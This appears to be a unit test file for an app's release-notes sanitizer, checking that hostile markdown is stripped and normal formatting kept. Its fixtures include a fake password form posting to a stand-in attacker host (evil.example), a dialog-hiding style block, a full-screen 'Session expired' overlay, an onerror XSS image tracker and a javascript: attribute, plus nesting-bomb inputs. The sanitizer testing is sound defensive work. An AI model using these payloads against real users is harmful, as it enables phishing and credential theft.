import { describe, expect, it } from "vite-plus/test";
import { renderReleaseNotes } from "../features/updates/releaseNotes";

// Release notes come from the update manifest and are not covered by the
// installer signature, so this payload is the attacker-controlled case: a
// password form styled to look like an app prompt, followed by ordinary
// markdown the dialog still has to render.
const notes = [
  "## Highlights",
  "",
  "- Faster startup",
  "- **Bold** and *italic* notes",
  "",
  '<form action="https://evil.example/steal" method="get">',
  '<label>Docker password <input name="password" type="password"></label>',
  '<button type="submit">Continue</button></form>',
  "",
  "<style>.appdialog{display:none}</style>",
  "",
  '<p style="position:fixed;inset:0;background:#fff">Session expired</p>',
  "",
  '<img src="https://evil.example/track.png" alt="tracker" onerror="alert(1)">',
  "",
  "| Platform | Status |",
  "| --- | --- |",
  "| Linux | Ready |",
  "",
  "```sh",
  "sbx version",
  "```",
  "",
  "[release notes](https://example.com/releases)",
].join("\n");

const render = (rendered: ReturnType<typeof renderReleaseNotes>) => {
  expect(rendered.kind).toBe("html");
  if (rendered.kind !== "html") throw new Error("expected HTML output");
  return new DOMParser().parseFromString(rendered.html, "text/html").body;
};

describe("release notes sanitizer", () => {
  it("drops forms, form controls, styles and embedded content", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("form")).toBeNull();
    expect(body.querySelector("input")).toBeNull();
    expect(body.querySelector("button")).toBeNull();
    expect(body.querySelector("style")).toBeNull();
    expect(body.querySelector("img")).toBeNull();
    expect(body.querySelector("[style]")).toBeNull();
    expect(body.querySelector("[action]")).toBeNull();
    expect(body.querySelector("[onerror]")).toBeNull();
  });

  it("keeps the markdown the dialog renders", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("h2")?.textContent).toBe("Highlights");
    expect(body.querySelectorAll("ul li")).toHaveLength(2);
    expect(body.querySelector("strong")?.textContent).toBe("Bold");
    expect(body.querySelector("em")?.textContent).toBe("italic");
    expect(body.querySelector("table th")?.textContent).toBe("Platform");
    expect(body.querySelector("pre code")?.textContent).toContain("sbx version");
    expect(body.querySelector("pre")?.getAttribute("tabindex")).toBe("0");
    expect(body.querySelector("a")?.getAttribute("href")).toBe(
      "https://example.com/releases",
    );
  });

  it("keeps only href, dropping data and aria attributes", () => {
    const hostile = [
      "[release notes](https://example.com/releases)",
      "",
      '<a href="https://example.com/update" data-foo="bar"',
      ' data-backdrop-close="true" aria-label="Open security settings"',
      ' aria-hidden="true">Install now</a>',
      "",
      '<p data-x="javascript:alert(1)" aria-hidden="false">Note</p>',
    ].join("\n");
    const body = render(renderReleaseNotes(hostile));

    const attributes = [...body.querySelectorAll("*")].flatMap((element) =>
      [...element.attributes].map((attribute) => attribute.name),
    );
    expect(
      attributes.filter(
        (name) => name.startsWith("data-") || name.startsWith("aria-"),
      ),
    ).toEqual([]);

    const link = body.querySelector('a[href="https://example.com/update"]');
    expect(link?.getAttribute("href")).toBe("https://example.com/update");
    expect(link?.textContent).toBe("Install now");
  });

  it("falls back to plain text on deeply nested blockquotes", () => {
    const nested = ">".repeat(3_351) + "x";
    const result = renderReleaseNotes(nested);
    expect(result).toEqual({ kind: "text", text: nested });
  });

  it("falls back to plain text on deeply indented nested lists", () => {
    const nestedLists = Array.from({ length: 100 }, (_, i) => `${"  ".repeat(i)}- item`).join("\n");
    const result = renderReleaseNotes(nestedLists);
    expect(result).toEqual({ kind: "text", text: nestedLists });
  });

  it("falls back to plain text on deeply nested inline emphasis", () => {
    const nestedInline = "*".repeat(3_000) + "x" + "*".repeat(3_000);
    const result = renderReleaseNotes(nestedInline);
    expect(result).toEqual({ kind: "text", text: nestedInline });
  });

  it("truncates release notes beyond the GitHub body size cap", () => {
    const oversized = "a".repeat(130_000);
    const result = renderReleaseNotes(oversized);
    expect(result.kind).toBe("html");
    if (result.kind === "html") {
      expect(result.html.length).toBeLessThan(126_000);
    }
  });
});
